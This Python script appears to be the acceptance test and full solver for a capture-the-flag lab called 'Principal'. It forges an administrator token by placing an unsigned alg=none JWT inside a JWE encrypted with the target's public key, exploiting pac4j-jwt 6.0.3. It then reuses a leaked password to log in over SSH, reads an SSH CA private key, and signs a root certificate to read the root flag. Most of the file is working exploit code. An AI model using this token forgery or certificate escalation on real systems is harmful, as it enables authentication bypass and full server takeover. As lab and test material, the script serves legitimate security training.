#!/usr/bin/env python3
import base64
import json
import os
import shutil
import subprocess
import sys
import tempfile
from datetime import datetime, timedelta, timezone
from pathlib import Path

import paramiko
import requests
from jwcrypto import jwk, jwt

TARGET = os.environ.get("TARGET", "http://127.0.0.1:8080").rstrip("/")
SSH_HOST = os.environ.get("SSH_HOST", "127.0.0.1")
SSH_PORT = int(os.environ.get("SSH_PORT", "2222"))
SSH_PASSWORD = "D3pl0y_$$H_Now42!"
EXPECTED = {
    "web": os.environ["EXPECTED_WEB_FLAG"],
    "user": os.environ["EXPECTED_USER_FLAG"],
    "root": os.environ["EXPECTED_ROOT_FLAG"],
}
EXPECT_VULNERABLE = os.environ.get("PAC4J_EXPECT_VULNERABLE", "1") == "1"
MODE = os.environ.get("PRINCIPAL_MODE", "root").lower()
assert MODE in {"web", "user", "root"}, MODE
EXPECTED_VERSION = "6.0.3" if EXPECT_VULNERABLE else "6.3.3"
TIMEOUT = 12


def require(condition, message):
    if not condition:
        raise RuntimeError(message)
    print("PASS: " + message)


def request(method, path, token=None, **kwargs):
    headers = dict(kwargs.pop("headers", {}))
    if token:
        headers["Authorization"] = "Bearer " + token
    return requests.request(method, TARGET + path, headers=headers, timeout=TIMEOUT, **kwargs)


def forge_admin_token():
    response = request("GET", "/api/auth/jwks")
    require(response.status_code == 200, "public JWKS endpoint is available")
    require(
        response.headers.get("X-Powered-By") == "pac4j-jwt/" + EXPECTED_VERSION,
        "target exposes the expected pac4j-jwt version"
    )
    keys = response.json().get("keys", [])
    require(len(keys) == 1, "JWKS exposes one public encryption key")
    key_data = keys[0]
    require(key_data.get("kty") == "RSA", "JWKS key is RSA")
    require(
        not ({"d", "p", "q", "dp", "dq", "qi"} & set(key_data)),
        "JWKS does not expose private RSA parameters"
    )

    public_key = jwk.JWK(**key_data)
    now = datetime.now(timezone.utc)
    claims = {
        "sub": "admin",
        "role": "ROLE_ADMIN",
        "iss": "principal-platform",
        "iat": int(now.timestamp()),
        "exp": int((now + timedelta(hours=1)).timestamp()),
    }

    # Match the public PoC's exact token shape: an unsigned compact PlainJWT
    # (alg=none, empty signature) becomes the claims string of the outer JWE.
    def b64url(value):
        if isinstance(value, str):
            value = value.encode()
        return base64.urlsafe_b64encode(value).rstrip(b"=").decode("ascii")

    inner = ".".join((
        b64url(json.dumps({"alg": "none"})),
        b64url(json.dumps(claims)),
        "",
    ))
    encrypted = jwt.JWT(
        header={
            "alg": "RSA-OAEP-256",
            "enc": "A128GCM",
            "cty": "JWT",
            "kid": "enc-key-1",
        },
        claims=inner,
    )
    encrypted.make_encrypted_token(public_key)
    return encrypted.serialize()


def check_public_business():
    home = request("GET", "/")
    require(
        home.status_code == 200 and b"Principal Internal Platform" in home.content,
        "public employee portal landing page renders"
    )
    for path in ("/about", "/help", "/login"):
        response = request("GET", path)
        require(response.status_code == 200, "public route " + path + " renders")
    announcements = request("GET", "/api/announcements")
    require(
        announcements.status_code == 200 and len(announcements.json()) >= 2,
        "public announcements are served from persisted application data"
    )


def login(username, password):
    response = request(
        "POST",
        "/api/auth/login",
        json={"username": username, "password": password},
    )
    require(response.status_code == 200, "normal login succeeds for " + username)
    data = response.json()
    require(data.get("tokenType") == "Bearer" and data.get("token"), "normal login issues a Bearer token")
    return data["token"]


def check_normal_accounts():
    analyst = login("analyst", "Analyst!2026")
    dashboard = request("GET", "/api/dashboard", analyst)
    require(
        dashboard.status_code == 200 and dashboard.json()["user"]["role"] == "ROLE_USER",
        "normal analyst reaches the authenticated dashboard"
    )
    require(request("GET", "/api/settings", analyst).status_code == 403,
            "normal analyst is denied administrator settings")
    require(request("GET", "/api/users", analyst).status_code == 403,
            "normal analyst is denied the employee directory")

    profile = request("GET", "/api/profile", analyst)
    require(profile.status_code == 200, "normal analyst can read their own profile")
    original_name = profile.json()["display_name"]
    changed_name = original_name if original_name.endswith(" Jr") else original_name + " Jr"
    updated = request("PUT", "/api/profile", analyst, json={"displayName": changed_name})
    require(
        updated.status_code == 200 and updated.json()["display_name"] == changed_name,
        "normal analyst can update their own profile"
    )
    reread = request("GET", "/api/profile", analyst)
    require(
        reread.status_code == 200 and reread.json()["display_name"] == changed_name,
        "profile update is persisted"
    )

    manager = login("manager", "Manager!2026")
    directory = request("GET", "/api/users?q=operations", manager)
    require(directory.status_code == 200, "manager can search the employee directory")
    rows = directory.json()["users"]
    require(
        rows and all(row["department"] == "Operations" for row in rows),
        "manager directory results remain scoped to their own department"
    )


def check_forged_token():
    forged = forge_admin_token()
    protected_segment = forged.split(".", 1)[0]
    protected_segment += "=" * (-len(protected_segment) % 4)
    protected_header = json.loads(base64.urlsafe_b64decode(protected_segment))
    require(
        protected_header.get("alg") == "RSA-OAEP-256"
        and protected_header.get("enc") == "A128GCM"
        and protected_header.get("cty") == "JWT"
        and protected_header.get("kid") == "enc-key-1",
        "forged JWE uses the exact Principal encryption headers"
    )
    response = request("GET", "/api/settings", forged)
    if EXPECT_VULNERABLE and response.status_code != 200:
        print(
            "DEBUG: forged JWE returned HTTP "
            + str(response.status_code)
            + ": "
            + response.text[:1000],
            file=sys.stderr,
        )
    if not EXPECT_VULNERABLE:
        require(response.status_code == 401, "patched pac4j-jwt rejected the same PlainJWT-in-JWE")
        return

    require(
        response.status_code == 200,
        "genuine pac4j-jwt accepted the PlainJWT-in-JWE and granted administrator access"
    )
    settings = response.json()
    require(
        settings["security"]["authFramework"] == "pac4j-jwt"
        and settings["security"]["authFrameworkVersion"] == EXPECTED_VERSION,
        "protected settings identify the genuine vulnerable authentication component"
    )
    require(
        settings["auditRecord"]["flag"] == EXPECTED["web"],
        "administrator-only audit record returns the exact Web Flag"
    )
    require(
        settings["security"]["encryptionKey"] == SSH_PASSWORD,
        "administrator settings disclose the deployment credential reused by SSH"
    )
    require(
        settings["infrastructure"]["sshCertAuth"] == "enabled"
        and settings["infrastructure"]["sshCaPath"] == "/opt/principal/ssh/",
        "administrator settings expose the SSH certificate-authentication context"
    )

    users = request("GET", "/api/users", forged)
    require(users.status_code == 200, "forged administrator can access the employee directory")
    service = next((row for row in users.json()["users"] if row["username"] == "svc-deploy"), None)
    require(service is not None, "employee directory identifies the svc-deploy service account")
    require(
        service["role"] == "deployer" and "SSH certificate auth" in service["note"],
        "service-account profile provides the SSH deployment clue"
    )


def check_no_direct_flag_routes():
    for path in ("/api/flag", "/flag", "/web.txt", "/user.txt", "/root.txt"):
        response = request("GET", path)
        require(response.status_code == 404, "no direct Flag route exists at " + path)


def ssh_command(client, command):
    stdin, stdout, stderr = client.exec_command(command, timeout=25)
    output = stdout.read().decode(errors="replace")
    error = stderr.read().decode(errors="replace")
    status = stdout.channel.recv_exit_status()
    return status, output, error


def check_ssh_chain():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        hostname=SSH_HOST,
        port=SSH_PORT,
        username="svc-deploy",
        password=SSH_PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=12,
        banner_timeout=12,
        auth_timeout=12,
    )
    try:
        status, identity, error = ssh_command(client, "id")
        require(
            status == 0 and "uid=1001(svc-deploy)" in identity and "deployers" in identity,
            "reused credential opens a real svc-deploy SSH session in the deployers group"
        )

        status, user_flag, error = ssh_command(client, "cat /home/svc-deploy/user.txt")
        require(
            status == 0 and user_flag.strip() == EXPECTED["user"],
            "svc-deploy reads the exact User Flag from its home directory"
        )
        status, denied, error = ssh_command(client, "cat /root/root.txt")
        require(
            status != 0 and "Permission denied" in (denied + error),
            "svc-deploy cannot directly read the root-only Flag"
        )

        if MODE == "user":
            return

        status, group_files, error = ssh_command(
            client, "find / -xdev -group deployers -ls 2>/dev/null; true"
        )
        require(
            status == 0
            and "/opt/principal/ssh/ca" in group_files
            and "/etc/ssh/sshd_config.d/60-principal.conf" in group_files,
            "deployers group enumeration reveals the SSH CA and sshd configuration"
        )

        status, ca_private_key, error = ssh_command(client, "cat /opt/principal/ssh/ca")
        require(
            status == 0 and "BEGIN OPENSSH PRIVATE KEY" in ca_private_key,
            "deployers member can read the real OpenSSH CA private key"
        )

        status, ca_fingerprint, error = ssh_command(client, "ssh-keygen -lf /opt/principal/ssh/ca.pub")
        require(
            status == 0 and ca_fingerprint.strip().startswith("4096 ") and "(RSA)" in ca_fingerprint,
            "the exposed SSH CA is the original RSA 4096-bit key type"
        )
        status, ca_readme, error = ssh_command(client, "cat /opt/principal/ssh/README.txt")
        require(
            status == 0 and "RSA 4096-bit" in ca_readme and "2025-11-15" in ca_readme,
            "the CA README identifies its automation purpose and key details"
        )
        status, ca_config, error = ssh_command(client, "cat /etc/ssh/sshd_config.d/60-principal.conf")
        require(
            status == 0 and "TrustedUserCAKeys /opt/principal/ssh/ca.pub" in ca_config,
            "sshd trusts the matching user certificate authority"
        )
        status, base_config, error = ssh_command(client, "cat /etc/ssh/sshd_config")
        require(
            status == 0
            and "UsePAM yes" in base_config
            and "PermitRootLogin prohibit-password" in ca_config
            and "AuthorizedPrincipalsFile" not in base_config + ca_config,
            "PAM is enabled, root permits certificate login and no principals allowlist is configured"
        )

        stat_status, permissions, error = ssh_command(
            client,
            "stat -c '%U:%G:%a %n' /opt/principal/ssh/ca /etc/ssh/sshd_config.d/60-principal.conf"
        )
        require(
            stat_status == 0
            and "root:deployers:640 /opt/principal/ssh/ca" in permissions
            and "root:deployers:640 /etc/ssh/sshd_config.d/60-principal.conf" in permissions,
            "CA private key and SSH policy are root-owned and group-readable only"
        )
    finally:
        client.close()

    require(
        shutil.which("ssh") is not None and shutil.which("ssh-keygen") is not None,
        "attacker environment provides real OpenSSH client tools"
    )
    with tempfile.TemporaryDirectory(prefix="principal-ssh-ca-") as temporary:
        work = Path(temporary)
        ca_file = work / "ca"
        ca_file.write_text(ca_private_key, encoding="utf-8")
        ca_file.chmod(0o600)
        identity_file = work / "id_root"
        subprocess.run(
            ["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", str(identity_file)],
            check=True, capture_output=True, text=True, timeout=20
        )
        subprocess.run(
            [
                "ssh-keygen", "-q", "-s", str(ca_file), "-I", "principal-e2e",
                "-n", "root", "-V", "+5m", str(identity_file) + ".pub"
            ],
            check=True, capture_output=True, text=True, timeout=20
        )
        certificate = str(identity_file) + "-cert.pub"
        command = [
            "ssh", "-F", "/dev/null", "-p", str(SSH_PORT),
            "-i", str(identity_file), "-o", "CertificateFile=" + certificate,
            "-o", "IdentitiesOnly=yes", "-o", "IdentityAgent=none",
            "-o", "PreferredAuthentications=publickey", "-o", "PasswordAuthentication=no",
            "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
            "-o", "ConnectTimeout=10", "root@" + SSH_HOST, "id -u && cat /root/root.txt"
        ]
        result = subprocess.run(command, capture_output=True, text=True, timeout=25)
        require(
            result.returncode == 0
            and result.stdout.splitlines()[:2] == ["0", EXPECTED["root"]],
            "real SSH CA signs a root certificate and OpenSSH returns the exact Root Flag"
        )


def main():
    print("== Principal full-chain acceptance ==")
    check_public_business()
    check_normal_accounts()
    check_forged_token()
    check_no_direct_flag_routes()
    if EXPECT_VULNERABLE and MODE == "web":
        print("ACCEPTANCE PASS: Principal Web Challenge stopped after the exact Web Flag")
        return
    if EXPECT_VULNERABLE:
        check_ssh_chain()
    completed = (
        {"user": "Web and User", "root": "Web, User and Root"}[MODE]
        if EXPECT_VULNERABLE
        else "patched JWT control"
    )
    print("ACCEPTANCE PASS: " + completed)


if __name__ == "__main__":
    try:
        main()
    except Exception as exc:
        print("FAIL: " + str(exc), file=sys.stderr)
        raise
